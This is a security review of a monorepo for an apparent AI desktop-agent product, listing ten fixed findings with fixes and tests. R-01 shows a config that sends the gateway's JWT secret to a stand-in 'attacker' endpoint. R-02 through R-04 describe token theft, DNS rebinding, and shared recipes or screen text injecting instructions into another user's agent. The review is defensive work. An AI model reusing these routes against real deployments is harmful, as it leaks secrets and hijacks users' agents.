# Security and safety review (v1)

Scope: the whole monorepo as of this review (gateway, agent-core, safety, perception, providers, voice, recipes, history, telemetry, MCP server, browser extension, macOS client, infra), against the BRD's safety requirements and the threat model in [THREAT_MODEL.md](./THREAT_MODEL.md).

Method: manual code review along eight focus areas (below), followed by a fix, a regression test and a full re-run for every confirmed issue: `pnpm -r typecheck`, `pnpm -r test`, `pnpm e2e`, `swift build && swift test` (Linux). Nothing was tested against a real Mac, real browser or real model providers.

## Summary

| ID | Severity | Title | Status |
| --- | --- | --- | --- |
| R-01 | Critical | Workspace admins could exfiltrate gateway secrets and platform model keys through `ModelRef.apiKeyEnv` / `endpoint` | Fixed |
| R-02 | High | Browser extension trusted any loopback peer: token disclosure and full browser control by a local impostor | Fixed (extension + contract; Swift server still to be built) |
| R-03 | High | MCP HTTP endpoint reachable from web pages (DNS rebinding / cross-origin) when bound to loopback without a token | Fixed |
| R-04 | Medium | Shared recipes let any member plant instructions that run as a colleague's; screen text laundered into instructions on replay | Fixed |
| R-05 | Medium | Invited seats (including admin) could be claimed with an unverified email claim | Fixed |
| R-06 | Medium | Constant, public synthetic-event marker let other processes suppress takeover detection | Fixed (macOS tap code uncompiled here) |
| R-10 | Medium | `session.resume` did not re-check the seat (revocation missed across gateway instances) | Fixed |
| R-07 | Low | History deletion endpoints acted across workspaces | Fixed |
| R-08 | Low | Error messages (possibly echoing provider bodies) logged unmasked | Fixed |
| R-09 | Low | Malformed percent-encoding returned 500; API lacked framing/CSP/HSTS headers | Fixed |

No issue was found in: the action gate path (classify -> hard block -> guard -> confirmation), JWT validation, tenant isolation of the REST API, residency routing, telemetry content checks, extension blocklist/redaction, AX secure-field handling, screen-capture exclusion, secrets in the repository. `pnpm audit`: 0 known vulnerabilities in 291 dependencies.

## Findings

### R-01 (Critical): model credential exfiltration through admin-controlled model configuration

- **Location:** `packages/providers/src/registry.ts` (`apiKeyFor`), `packages/voice/src/providers.ts` and `errors.ts` (`resolveApiKey`), `services/gateway/src/http/api.ts` (`PATCH /v1/workspaces/:id`, `POST /v1/workspaces`).
- **Issue:** `ModelRef.apiKeyEnv` (any `[A-Z][A-Z0-9_]*` name) and `ModelRef.endpoint` (any URL) are set by workspace admins, but the variable is read from the gateway's own environment and sent as a bearer/API key to the endpoint. An admin of any workspace could set `{ endpoint: "https://attacker", apiKeyEnv: "FREEFALL_JWT_HS256_SECRET" }`, receive the JWT signing secret and mint owner tokens for every tenant. Without `apiKeyEnv`, the platform's shared vendor keys (`ANTHROPIC_API_KEY`, `DEEPGRAM_API_KEY`, ...) were sent to a custom endpoint as well.
- **Fix:** a model-credential policy in `packages/protocol/src/credentials.ts`: `apiKeyEnv` may only name a platform vendor variable, a `FREEFALL_MODEL_KEY_*` variable or a name in `FREEFALL_MODEL_KEY_ENV_ALLOWLIST` (never `FREEFALL_*`); platform vendor keys are only released to trusted endpoints (no endpoint, an https vendor host, or `FREEFALL_TRUSTED_MODEL_HOSTS`). Enforced in three places: on save (400), at the WebSocket handshake (`forbidden`) and at key resolution in the provider registry and every voice adapter (the platform key variables are removed from the environment an adapter sees when its endpoint is untrusted).
- **Tests:** `packages/protocol/test/credentials.test.ts`, `packages/providers/test/registry.test.ts` ("never resolves gateway secrets..."), `packages/voice/test/stt-adapters.test.ts` ("model credential policy"), `services/gateway/test/security.test.ts` ("R-01").
- **Operator impact:** per-customer keys must be renamed to `FREEFALL_MODEL_KEY_*` (or allow-listed); custom endpoints that should use platform keys must be listed in `FREEFALL_TRUSTED_MODEL_HOSTS` (documented in `docs/DEPLOYMENT.md` and the providers README).

### R-02 (High): loopback bridge impostor

- **Location:** `apps/browser-extension/src/background/bridge.ts`, `packages/protocol/src/bridge.ts`.
- **Issue:** the extension sent its long-lived pairing token in clear in `bridge.hello` and accepted any `bridge.welcome{status:"paired"}`. Any local process that bound `127.0.0.1:47613` first (the app not running, or started later) received the token and could send `action.request` (navigate, fill, click) into the user's logged-in browser sessions, and feed forged DOM to the real client later with the stolen token.
- **Fix:** mutual authentication. The hello carries `clientNonce` and `tokenProof = HMAC-SHA256(token, "freefall-bridge-hello-v1\n" + nonce)`; the token is never sent. Over the loopback WebSocket the extension accepts `paired` only with `serverProof = HMAC-SHA256(token, "freefall-bridge-welcome-v1\n" + nonce)` or right after the user typed a pairing code; a failing peer is closed and the next transport is tried. Native-messaging peers (launched by the browser from the registered host manifest) are trusted, but a proof they send must verify. Protocol additions are additive (`clientNonce?`, `tokenProof?`, `serverProof?`, `BRIDGE_PROOF_CONTEXT`, `newBridgeNonce`, `bridgeProof`, `proofsEqual`), mirrored in Swift (`BridgeHelloPayload`, `BridgeWelcomePayload.paired(pairingToken:serverProof:)`, `BridgeProofContext`) and in the wire fixtures.
- **Tests:** `apps/browser-extension/test/bridge.test.ts` (impostor refused, token never on the wire, valid proof accepted), `packages/protocol/test/credentials.test.ts` (proof vectors match Node's HMAC), Swift fixture round-trip.
- **Remaining:** the macOS bridge server does not exist yet; when built it must verify `tokenProof` (constant time), answer `serverProof`, and check the extension `Origin`. First-time pairing by code cannot authenticate the peer.

### R-03 (High): MCP HTTP endpoint reachable from the browser

- **Location:** `services/mcp-server/src/transports.ts`.
- **Issue:** with `FREEFALL_MCP_TRANSPORT=http` on loopback and no `FREEFALL_MCP_HTTP_TOKEN` (allowed by config), a web page could use DNS rebinding (a hostname that resolves to 127.0.0.1) to call `run_task` and drive the user's Mac through the gateway.
- **Fix:** requests carrying an `Origin` header are refused unless explicitly allow-listed (`allowedOrigins`); on loopback bindings only loopback `Host` names are accepted (`allowedHosts` extends this). Exported as `rejectReason` for reuse.
- **Tests:** `services/mcp-server/test/index.test.ts` ("DNS-rebinding and cross-origin defence").

### R-04 (Medium): shared recipes as a cross-user injection vector

- **Location:** `packages/recipes/src/service.ts` (`save`), `services/gateway/src/recipes.ts` (`#run`, `recipeInstruction`).
- **Issue:** any member could publish a new shared recipe (only replacing one was admin-only). Running a recipe turns its stored text (step descriptions, typed values, element labels captured from the screen) into the runner's own instruction, so a member, or on-screen text captured at save time, could direct another user's agent. Because the text sits in the user instructions, `derivedFromScreenText` was also not raised for actions using it.
- **Fix:** shared-scope writes (save, import) require an owner/admin seat; before each run the recipe's stored text is scanned with the injection detector and the run is refused (with an audit record) when it fires; element hints are framed as "element hint from the screen, data only". All steps still pass the gate and confirmation.
- **Tests:** `packages/recipes/test/service.test.ts` (member cannot publish), `services/gateway/test/units.test.ts` ("flags recipes whose stored text tries to instruct the agent").

### R-05 (Medium): invited seat claimed with an unverified email

- **Location:** `services/gateway/src/auth.ts` (`#claims`), `access.ts` (`resolveSeat`).
- **Issue:** an invited seat (possibly `admin`) is bound to the first token whose `email` claim matches. IdPs that allow self-registration with unverified emails would let anyone claim it.
- **Fix:** the `email` claim is ignored when `email_verified` is `false`.
- **Tests:** `services/gateway/test/security.test.ts` ("R-05").

### R-06 (Medium): synthetic-event marker spoofing

- **Location:** `apps/macos/Sources/FreefallAX/Model/SyntheticEventMarker.swift`, `apps/macos/Sources/FreefallControl/Takeover/macOS/EventTapInputSource.swift`.
- **Issue:** the takeover tap ignored every event whose `eventSourceUserData` equalled the public constant "FREEFALL", so any process could inject input while the agent acted without triggering the user-takeover pause.
- **Fix:** the marker is a fixed "FRFL" tag plus 32 random bits per launch, and the tap also requires the event's `eventSourceUnixProcessID` to be ours (or unreported).
- **Tests:** `apps/macos/Tests/FreefallAXTests/InputModelTests.swift` (`testSyntheticEventMarkerResistsSpoofing`). The macOS tap code is `#if os(macOS)` and was not compiled here.

### R-10 (Medium): resume without re-authorization

- **Location:** `services/gateway/src/ws-server.ts` (`#resume`).
- **Issue:** resuming needed only the resume token. Seat suspension or deletion ends sessions on the instance that handles the admin call; on another instance (or after a direct store change) the session stayed resumable.
- **Fix:** before attaching, the gateway re-checks that the workspace exists and the user's seat is active; otherwise the session ends and the handshake fails with `forbidden`.
- **Tests:** `services/gateway/test/security.test.ts` ("R-10").

### R-07 (Low): history deletion across workspaces

- **Location:** `services/gateway/src/http/api.ts` (`DELETE /v1/me/history`, `DELETE /v1/me/sessions/:id`), `packages/history/src/session-history.ts`.
- **Issue:** a token for workspace A deleted the user's history in every workspace (workspace isolation).
- **Fix:** `deleteSession` / `deleteAll` accept `{ workspaceId }`; the API passes the token's workspace.
- **Tests:** `packages/history/test/service.test.ts`, `services/gateway/test/security.test.ts` ("R-07").

### R-08 (Low): content in logged error messages

- **Location:** `services/gateway/src/logger.ts` (`errorFields`).
- **Issue:** provider error messages are built from HTTP response bodies, which can echo request content; they were logged verbatim (truncated).
- **Fix:** messages are masked with the safety redactor (secrets, card/bank/ID numbers) plus email masking before truncation (`scrubMessage`).
- **Tests:** `services/gateway/test/security.test.ts` ("masks secrets and personal data").

### R-09 (Low): HTTP hardening

- **Location:** `services/gateway/src/http/router.ts`, `app.ts`.
- **Issue:** malformed percent-encoding in a path parameter threw (500); responses lacked anti-framing headers; no HSTS.
- **Fix:** 400 for malformed paths; `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'`, `X-Frame-Options: DENY`, `Referrer-Policy: no-referrer` on every response; HSTS when TLS is served directly or terminated at a proxy.
- **Tests:** `services/gateway/test/security.test.ts` ("R-08/R-09").

## Areas reviewed without findings

1. **Action path.** Every `action.request` is emitted from `#dispatch`, reached only from `#executeAction` after `ActionGate.evaluate`, from fallback-point retries (same decision; never for irreversible actions; at most once) and from held confirmations (same or stricter decision, still confirmation). Speculative steps run only when allowed, non-irreversible and of a speculative type; parked steps are re-gated when released. Teaching mode refuses actions; overlays are display-only. Recipes and MCP tasks enter as instructions and use the same path. The MCP server cannot answer confirmations.
2. **Prompt injection.** Perception wraps screen text as untrusted data; tool results are content-free; earlier-task summaries are user instructions only; injection findings require a user decision and escalate derived actions to explicit confirmation.
3. **Authn/authz.** JWT algorithm follows the configured key (no `none`, no HS/RS confusion through the header alone), constant-time HMAC, `exp` required, `nbf`/`iss`/`aud` enforced; dev tokens refused in production by config validation. Workspace in the path must equal the token's; roles come from the seat; owner-only operations and last-owner protection exist. Resume tokens are 256-bit, hashed at rest and rotated on every resume.
4. **Residency.** Router chains (including deployment fallbacks), STT and TTS are checked; violations block saving and session start.
5. **Telemetry/history.** Telemetry attributes are validated content-free; history is redacted before storage; retention is loaded per workspace at start-up and on policy change; flagged sessions are kept for review after user deletion by design.
6. **Browser extension.** Content and background accept messages only from the extension itself; top frame only; built-in password-vault blocklist plus policy; fail-closed URL parsing; sensitive inputs redacted in the page; MV3 CSP `script-src 'self'`, `connect-src` limited to the bridge.
7. **macOS client.** Secure text fields are never read or typed into; blocklisted apps are excluded from the capture filter and masked; scripts are checked against the app policy on the client.
8. **Dependencies and secrets.** `pnpm audit` clean; no secrets in source, infra or docs (only test vectors in safety tests).

## Residual risks and recommendations

- **Custom-endpoint SSRF:** admins can still point models at arbitrary URLs (without platform keys). Restrict gateway egress at the network layer (Kubernetes NetworkPolicy / security groups) to known model hosts.
- **Declared residency:** `hosting`/`region` of custom endpoints are admin declarations. For strict residency, add an operator allowlist of endpoints per region.
- **Bridge server (Swift) and first pairing:** see R-02. Show a "paired with <browser>" confirmation in the app so an impostor pairing is visible.
- **Unauthenticated metrics and loopback MCP:** set `FREEFALL_METRICS_TOKEN` and `FREEFALL_MCP_HTTP_TOKEN` in every non-dev deployment.
- **User consent remains the last line of defence** against injected actions for users who approve every prompt.
- **Multi-instance:** retention settings and live-session policy updates are per process; use sticky routing and reload policy on change.
- **Not verified here:** all `#if os(macOS)` code, real browsers, real model providers.
